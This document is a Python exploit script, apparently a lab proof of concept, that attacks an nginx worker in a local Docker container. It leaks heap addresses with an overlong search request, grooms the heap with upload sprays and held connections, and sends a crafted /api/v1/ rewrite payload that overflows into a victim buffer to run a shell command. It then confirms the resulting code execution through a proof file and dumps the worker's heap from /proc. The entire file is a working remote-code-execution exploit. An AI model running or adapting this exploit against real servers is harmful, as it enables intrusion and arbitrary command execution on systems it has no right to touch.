import socket, struct, time, os, sys, json, subprocess

PORT = int(os.environ.get("LAB_PORT", "19323"))
HOST = "127.0.0.1"
BODY_LEN = 4000
N_SPRAY = int(os.environ.get("N_SPRAY", "8"))
N_POSTV = int(os.environ.get("N_POSTV", "24"))
FODDER = int(os.environ.get("FODDER", "1"))
N_PAD = int(os.environ.get("N_PAD", "1129"))
K_ESC = int(os.environ.get("K_ESC", "1005"))
CMD = os.environ.get("CMD", "id > /tmp/rce_proof")
MODE = os.environ.get("MODE", "complete")
OUT = os.environ.get("DUMP_OUT", "/root/phase10_tx/c7lab/heapdump_v3.bin")
META = OUT + ".json"
CLOSE_V = os.environ.get("CLOSE_V", "0") == "1"
HOLD = float(os.environ.get("HOLD", "2"))
TARGET_HEX = os.environ.get("TARGET_HEX", "5959")

def conn(): return socket.create_connection((HOST, PORT), timeout=5)

def send_raw(req, t=6):
    s = socket.socket(); s.settimeout(t); s.connect((HOST, PORT)); s.sendall(req); ch = []
    try:
        while True:
            d = s.recv(8192)
            if not d: break
            ch.append(d)
    except socket.timeout: pass
    s.close(); return b"".join(ch)

def warmup_leak(warm=40):
    for _ in range(warm):
        send_raw(b"GET /search/" + b"+" * 300 + b" HTTP/1.1\r\nHost:x\r\nConnection:close\r\n\r\n")
    return send_raw(b"GET /search/" + b"+" * 350 + b" HTTP/1.1\r\nHost:x\r\nConnection:close\r\n\r\n")

def up(s, body):
    s.sendall(b"POST /api/upload HTTP/1.1\r\nHost: l\r\nContent-Length: " + str(BODY_LEN + 1).encode() +
              b"\r\nConnection: keep-alive\r\n\r\n")
    time.sleep(0.002); s.sendall(body)

def make_cmd(cmd):
    p = cmd.encode() + b"\x00"
    return p + b"A" * (BODY_LEN - len(p))

def make_tiled(a, b):
    return (struct.pack("<QQQ", a, b, 0) * (BODY_LEN // 24 + 1))[:BODY_LEN]

def find_worker():
    out = subprocess.check_output(["docker", "top", "c7nginx", "-eo", "pid,cmd"]).decode()
    for line in out.splitlines():
        if "nginx: worker process" in line:
            return int(line.split()[0])
    return None

SNAP = os.environ.get("SNAP", "0") == "1"
def snap(name):
    if not SNAP: return
    pid = find_worker()
    maps = open("/proc/%d/maps" % pid).read().splitlines()
    heap_lo, heap_hi = None, None
    for l in maps:
        p = l.split(); lo, hi = [int(x, 16) for x in p[0].split("-")]
        if len(p) > 5 and p[5] == "[heap]":
            heap_lo = lo if heap_lo is None else min(heap_lo, lo)
            heap_hi = hi if heap_hi is None else max(heap_hi, hi)
    with open("/proc/%d/mem" % pid, "rb", 0) as f:
        f.seek(heap_lo); data = f.read(heap_hi - heap_lo)
    fn = OUT + "." + name
    with open(fn, "wb") as f: f.write(data)
    with open(fn + ".json", "w") as f:
        json.dump({"pid": pid, "heap_lo": heap_lo, "heap_hi": heap_hi}, f)
    print("snap %s -> %s (heap %x-%x)" % (name, fn, heap_lo, heap_hi)); sys.stdout.flush()

def dump_heap():
    pid = find_worker()
    print("worker host pid:", pid)
    maps = open("/proc/%d/maps" % pid).read().splitlines()
    regs = []
    heap_lo, heap_hi = None, None
    for l in maps:
        p = l.split(); lo, hi = [int(x, 16) for x in p[0].split("-")]
        regs.append([lo, hi, p[1], p[5] if len(p) > 5 else ""])
        if len(p) > 5 and p[5] == "[heap]":
            heap_lo = lo if heap_lo is None else min(heap_lo, lo)
            heap_hi = hi if heap_hi is None else max(heap_hi, hi)
    print("heap range: %x-%x (size %#x)" % (heap_lo, heap_hi, heap_hi - heap_lo))
    with open("/proc/%d/mem" % pid, "rb", 0) as f:
        f.seek(heap_lo); data = f.read(heap_hi - heap_lo)
    with open(OUT, "wb") as f: f.write(data)
    with open(META, "w") as f:
        json.dump({"pid": pid, "heap_lo": heap_lo, "heap_hi": heap_hi, "maps": regs}, f)
    print("dumped", len(data), "bytes to", OUT)

def main():
    t0 = time.time()
    resp = warmup_leak(40)
    h = resp.find(b"\r\n\r\n")
    body = resp[h + 4:].rstrip(b"\n") if h >= 0 else b""
    pre = b"Search temporarily unavailable. Query: "
    args = body[len(pre):] if body.startswith(pre) else b""
    print("[%.2f] warmup+leak done len(args)=%d" % (time.time()-t0, len(args)))
    if len(args) >= 1489 + 8:
        lr = struct.unpack_from("<Q", args, 1729)[0] if len(args) >= 1737 else 0
        hr = struct.unpack_from("<Q", args, 1489)[0]
        print("leak[1729]=%#x leak[1489]=%#x" % (lr, hr))
    sys.stdout.flush()
    sprays = []
    for i in range(N_SPRAY):
        s = conn(); up(s, make_cmd(CMD) if i == 0 else make_tiled(0x1111111122222222, 0x3333333344444444)); sprays.append(s)
        time.sleep(0.012)
    time.sleep(0.4)
    # a: rift request, partial headers (parked before dispatch)
    payload = b"A" * N_PAD + b"+" * K_ESC + bytes.fromhex(TARGET_HEX)
    a = conn()
    a.sendall(b"GET /api/v1/" + payload + b" HTTP/1.1\r\nHost:l\r\n")
    time.sleep(0.25)
    # postv tiled sprays (fill heap top, provide tiled records)
    postv = []
    for _ in range(N_POSTV):
        try:
            s = conn(); up(s, make_tiled(0x1111111122222222, 0x3333333344444444)); postv.append(s)
        except Exception as e: print("postv fail", e)
        time.sleep(0.005)
    time.sleep(0.3)
    snap("postv")
    # fodder: keep-alive connection completing /healthz -> frees hdrbuf+reqpool -> 0x1820 free chunk
    fodders = []
    for _ in range(FODDER):
        try:
            f = conn()
            f.sendall(b"GET /healthz HTTP/1.1\r\nHost:l\r\nConnection: keep-alive\r\n\r\n")
            time.sleep(0.05)
            try: f.settimeout(1); f.recv(4096)
            except Exception: pass
            fodders.append(f)
        except Exception as e: print("fodder fail", e)
        time.sleep(0.05)
    time.sleep(0.1)
    snap("fodder")
    # Y: tiny partial GET -> conn pool + hdrbuf from bins, reqpool at top (C)
    y = conn()
    y.sendall(b"GET /api/v1/ HTTP/1.1\r\nHost:l\r\n")
    time.sleep(0.08)
    snap("y")
    # v: victim held POST tiled -> conn pool + hdrbuf from bins, reqpool right after C (V = C+0x1010)
    v = conn(); up(v, make_tiled(0x1111111122222222, 0x3333333344444444))
    time.sleep(0.3)
    snap("v")
    print("[%.2f] parked; sprays=%d postv=%d fodder=%d" % (time.time()-t0, len(sprays), len(postv), len(fodders))); sys.stdout.flush()
    # close Y -> free C (standalone 0x1010 chunk right before V)
    y.close()
    time.sleep(0.2)
    snap("yclose")
    # complete a headers -> rewrite -> A1 from top -> S block from freed C -> overflow into V
    a.sendall(b"X-Delay:60\r\nConnection:close\r\n\r\n")
    print("[%.2f] a completed" % (time.time()-t0)); sys.stdout.flush()
    time.sleep(0.9)
    if MODE == "complete":
        dump_heap()
    if CLOSE_V:
        v.close()
        print("[%.2f] v closed" % (time.time()-t0)); sys.stdout.flush()
        time.sleep(0.6)
        r = subprocess.run(["docker", "exec", "c7nginx", "bash", "-c", "ls -la /tmp/rce_proof 2>&1; cat /tmp/rce_proof 2>&1"], capture_output=True)
        print("PROOF:", r.stdout.decode(errors="replace").strip())
    time.sleep(HOLD)
    for s in sprays + postv + fodders + [a, v]:
        try: s.close()
        except Exception: pass

if __name__ == "__main__":
    main()
